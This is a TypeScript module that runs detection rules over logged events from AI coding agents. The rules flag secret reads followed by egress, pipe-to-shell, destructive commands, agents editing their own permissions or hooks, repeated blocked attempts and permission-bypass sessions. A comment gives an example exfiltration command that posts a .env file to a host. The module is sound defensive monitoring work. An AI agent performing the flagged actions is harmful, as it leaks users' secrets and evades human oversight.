/**
 * Behavioural detections over minimised runtime events (Claude Code, Codex).
 *
 * Input: stored rows only (tool category, tool name, decision, coarse risk
 * tags, permission mode, times, hashed session). Output: detections with a
 * rule code, severity, the evidence that supports them (event ids, tags,
 * times — never content) and a stable dedupe key. Deterministic and pure: the
 * same rows always give the same detections, so a re-run is idempotent.
 *
 * What a detection is NOT: proof of an attack. "Possible exfiltration" means
 * "a secret location was read and, later in the same session, the agent
 * talked to an unknown host" — the plain-language text says so.
 */
import type { Harness, RiskTag } from "./contract";

export interface DetectionEventRow {
    id: string;
    harness: Harness;
    session_hash: string;
    repo_hash: string | null;
    repo_label?: string | null;
    event_name: string;
    tool_category: string;
    tool_name: string | null;
    decision: string | null;
    enforced: boolean;
    risk_tags: string[] | null;
    permission_mode?: string | null;
    occurred_at: string;
}

export const DETECTION_RULES = [
    "possible_exfiltration",
    "agent_self_permission_change",
    "ci_workflow_modified",
    "destructive_command",
    "pipe_to_shell",
    "credential_access",
    "privilege_escalation",
    "infra_change",
    "policy_fighting",
    "new_mcp_server",
    "bypass_mode_session",
    "volume_anomaly",
] as const;
export type DetectionRule = (typeof DETECTION_RULES)[number];
export type DetectionSeverity = "low" | "medium" | "high";

export interface Detection {
    rule: DetectionRule;
    severity: DetectionSeverity;
    harness: Harness;
    /** Hashed session (null for workspace-level rules: new MCP server, volume). */
    sessionHash: string | null;
    repoHash: string | null;
    repoLabel: string | null;
    /** Stable identity: one detection (and one case) per session and rule, per server, or per day. */
    dedupeKey: string;
    firstSeenAt: string;
    lastSeenAt: string;
    /** Supporting events (ids of minimised rows), at most 10. */
    eventIds: string[];
    tags: RiskTag[];
    /** How many matching events. */
    count: number;
    /** Extra non-sensitive facts for the explanation (configuration names, counts). */
    params: Record<string, string | number>;
}

/** Tags worth an immediate per-session pass after ingest (the rest wait for the daily job). */
export const SESSION_TRIGGER_TAGS: readonly RiskTag[] = [
    "secret_path_read", "credential_file", "env_dump", "network_egress_unknown", "web_fetch_external", "agent_config_write", "ci_config_write",
    "destructive_fs", "destructive_fs_broad", "force_push", "history_rewrite", "db_destructive", "pipe_to_shell", "privilege_escalation", "infra_apply",
];

/** Should the events route run this session's rules right away? Bypass mode counts once, at SessionStart. */
export function triggersSessionPass(e: { eventName: string; riskTags: readonly string[]; decision: string | null }): boolean {
    if (e.decision === "block" || e.eventName === "PermissionDenied") return true;
    if (e.eventName === "SessionStart" && e.riskTags.includes("permission_mode_bypass")) return true;
    return e.riskTags.some((t) => (SESSION_TRIGGER_TAGS as readonly string[]).includes(t));
}

export const EXFIL_WINDOW_MS = 30 * 60_000;
export const POLICY_FIGHT_MIN = 3;
export const VOLUME_MIN_EVENTS = 200;
export const VOLUME_FACTOR = 3;
const MAX_EVIDENCE = 10;

const SEVERITY_RANK: Record<DetectionSeverity, number> = { high: 0, medium: 1, low: 2 };
const tagsOf = (e: DetectionEventRow): string[] => (Array.isArray(e.risk_tags) ? e.risk_tags : []);
const has = (e: DetectionEventRow, ...t: RiskTag[]) => t.some((x) => tagsOf(e).includes(x));
const time = (e: DetectionEventRow) => Date.parse(e.occurred_at);

function build(rule: DetectionRule, severity: DetectionSeverity, events: DetectionEventRow[], key: string, tags: RiskTag[], params: Record<string, string | number> = {}, session = true): Detection {
    const sorted = [...events].sort((a, b) => a.occurred_at.localeCompare(b.occurred_at) || a.id.localeCompare(b.id));
    const first = sorted[0];
    const label = sorted.find((e) => e.repo_label)?.repo_label ?? null;
    return {
        rule, severity, harness: first.harness, sessionHash: session ? first.session_hash : null, repoHash: first.repo_hash, repoLabel: label,
        dedupeKey: key.slice(0, 200), firstSeenAt: first.occurred_at, lastSeenAt: sorted[sorted.length - 1].occurred_at,
        eventIds: sorted.slice(0, MAX_EVIDENCE).map((e) => e.id), tags: [...new Set(tags)].sort(), count: sorted.length, params,
    };
}

/** Rules that look at one session at a time. */
export function detectSession(events: DetectionEventRow[]): Detection[] {
    if (!events.length) return [];
    const ev = [...events].sort((a, b) => a.occurred_at.localeCompare(b.occurred_at) || a.id.localeCompare(b.id));
    const s = ev[0].session_hash;
    const key = (rule: DetectionRule) => `${rule}:${s}`;
    const out: Detection[] = [];
    // Only the decision point is counted for tool calls (Pre and Post repeat the same call).
    const calls = ev.filter((e) => e.event_name === "PreToolUse" || e.event_name === "PermissionDenied");

    // 1. Secret read → later egress to an unknown host or an external fetch, same session, within 30 minutes.
    const secretReads = calls.filter((e) => has(e, "secret_path_read", "credential_file", "env_dump"));
    if (secretReads.length) {
        const pairs: DetectionEventRow[] = [];
        for (const r of secretReads) {
            const egress = calls.find((e) => time(e) >= time(r) && time(e) - time(r) <= EXFIL_WINDOW_MS && e.id !== r.id && has(e, "network_egress_unknown", "web_fetch_external"));
            // The same command can read and send (curl --data @.env https://x): that counts too.
            const same = has(r, "network_egress_unknown", "web_fetch_external");
            if (egress || same) { pairs.push(r); if (egress) pairs.push(egress); }
        }
        if (pairs.length) out.push(build("possible_exfiltration", "high", [...new Map(pairs.map((p) => [p.id, p])).values()], key("possible_exfiltration"), ["secret_path_read", "network_egress_unknown"].filter((t) => pairs.some((p) => has(p, t as RiskTag))) as RiskTag[]));
    }
    // 2. The agent edited its own permissions, hooks, MCP servers or instructions.
    const selfEdit = calls.filter((e) => has(e, "agent_config_write"));
    if (selfEdit.length) out.push(build("agent_self_permission_change", "high", selfEdit, key("agent_self_permission_change"), ["agent_config_write"]));
    // 3. CI pipeline definitions.
    const ci = calls.filter((e) => has(e, "ci_config_write"));
    if (ci.length) out.push(build("ci_workflow_modified", "medium", ci, key("ci_workflow_modified"), ["ci_config_write"]));
    // 4. Destructive commands: high when broad (root/home/outside the project), a database drop or a force push.
    const destructive = calls.filter((e) => has(e, "destructive_fs", "destructive_fs_broad", "force_push", "history_rewrite", "db_destructive"));
    if (destructive.length) {
        const high = destructive.some((e) => has(e, "destructive_fs_broad", "db_destructive", "force_push"));
        const t = (["destructive_fs", "destructive_fs_broad", "force_push", "history_rewrite", "db_destructive"] as RiskTag[]).filter((x) => destructive.some((e) => has(e, x)));
        out.push(build("destructive_command", high ? "high" : "medium", destructive, key("destructive_command"), t));
    }
    // 5. Download piped straight into a shell or interpreter.
    const pipe = calls.filter((e) => has(e, "pipe_to_shell"));
    if (pipe.length) out.push(build("pipe_to_shell", "high", pipe, key("pipe_to_shell"), ["pipe_to_shell"]));
    // 6. Credential stores (SSH keys, cloud CLI credentials, registry tokens) read without a following egress.
    const creds = calls.filter((e) => has(e, "credential_file"));
    if (creds.length && !out.some((d) => d.rule === "possible_exfiltration")) out.push(build("credential_access", "medium", creds, key("credential_access"), ["credential_file"]));
    // 7. sudo / su / doas.
    const priv = calls.filter((e) => has(e, "privilege_escalation"));
    if (priv.length) out.push(build("privilege_escalation", "medium", priv, key("privilege_escalation"), ["privilege_escalation"]));
    // 8. Infrastructure: IaC files written or live changes (terraform apply, kubectl delete…).
    const infra = calls.filter((e) => has(e, "infra_write", "infra_apply"));
    if (infra.length) out.push(build("infra_change", infra.some((e) => has(e, "infra_apply")) ? "medium" : "low", infra, key("infra_change"), (["infra_write", "infra_apply"] as RiskTag[]).filter((x) => infra.some((e) => has(e, x)))));
    // 9. The agent keeps trying what the policy blocks (or what the harness denied).
    const blocked = calls.filter((e) => e.decision === "block" || e.event_name === "PermissionDenied");
    if (blocked.length >= POLICY_FIGHT_MIN) out.push(build("policy_fighting", "medium", blocked, key("policy_fighting"), [], { blocked: blocked.length }));
    // 10. A session running with permission checks bypassed.
    const bypass = ev.filter((e) => has(e, "permission_mode_bypass") || e.permission_mode === "bypassPermissions");
    if (bypass.length) out.push(build("bypass_mode_session", "medium", bypass, key("bypass_mode_session"), ["permission_mode_bypass"]));
    return out;
}

const serverOf = (toolName: string | null) => /^mcp__(.+?)__[^_]/.exec(toolName ?? "")?.[1] ?? null;
const dayOf = (d: Date) => d.toISOString().slice(0, 10);

/**
 * Workspace rules: an MCP server first used in the last 24 h (not seen before in
 * the retained window), and today's volume against the workspace's own baseline.
 */
export function detectWorkspace(events: DetectionEventRow[], now: Date, windowStart: Date): Detection[] {
    const out: Detection[] = [];
    const recentFrom = now.getTime() - 86_400_000;
    // Only when there is history before the last day: on the first day everything would be "new".
    const hasHistory = events.some((e) => time(e) < recentFrom && time(e) >= windowStart.getTime());
    if (hasHistory) {
        const byServer = new Map<string, DetectionEventRow[]>();
        for (const e of events) {
            // A tool call (hooks) or a connection reported by telemetry (OpenTelemetry, v73) both show the server in use.
            if (e.tool_category !== "mcp" || (e.event_name !== "PreToolUse" && e.event_name !== "McpServerConnection")) continue;
            const s = serverOf(e.tool_name);
            if (!s || !/^[A-Za-z0-9_-]{1,60}$/.test(s)) continue;
            byServer.set(s, [...(byServer.get(s) ?? []), e]);
        }
        for (const [server, rows] of byServer) {
            if (rows.some((e) => time(e) < recentFrom)) continue;
            out.push(build("new_mcp_server", "medium", rows, `new_mcp_server:${server}`, rows.some((e) => has(e, "mcp_unapproved_server")) ? ["mcp_unapproved_server"] : [], { server }, false));
        }
    }
    // Volume: tool calls in the last 24 h vs the daily average of the previous days in the window.
    const calls = events.filter((e) => e.event_name === "PreToolUse");
    const last = calls.filter((e) => time(e) >= recentFrom);
    const prior = calls.filter((e) => time(e) < recentFrom && time(e) >= windowStart.getTime());
    const priorDays = Math.max(0, Math.floor((recentFrom - windowStart.getTime()) / 86_400_000));
    const priorActiveDays = new Set(prior.map((e) => e.occurred_at.slice(0, 10))).size;
    if (priorDays >= 3 && priorActiveDays >= 3 && last.length >= VOLUME_MIN_EVENTS) {
        const avg = prior.length / priorActiveDays;
        if (last.length > VOLUME_FACTOR * avg) out.push(build("volume_anomaly", "low", last, `volume_anomaly:${dayOf(now)}`, [], { last24h: last.length, dailyAverage: Math.round(avg) }, false));
    }
    return out;
}

/** All detections for a set of rows (any number of sessions), most severe first. */
export function detectAll(events: DetectionEventRow[], now: Date, windowStart: Date, opts: { sessionsSince?: Date } = {}): Detection[] {
    const sessions = new Map<string, DetectionEventRow[]>();
    const since = opts.sessionsSince?.getTime() ?? -Infinity;
    for (const e of events) sessions.set(e.session_hash, [...(sessions.get(e.session_hash) ?? []), e]);
    const out: Detection[] = [];
    for (const rows of sessions.values()) {
        // Sessions with no activity in the recent window were already examined by an earlier pass.
        if (!rows.some((e) => time(e) >= since)) continue;
        out.push(...detectSession(rows));
    }
    out.push(...detectWorkspace(events, now, windowStart));
    return out.sort((a, b) => SEVERITY_RANK[a.severity] - SEVERITY_RANK[b.severity] || a.dedupeKey.localeCompare(b.dedupeKey));
}
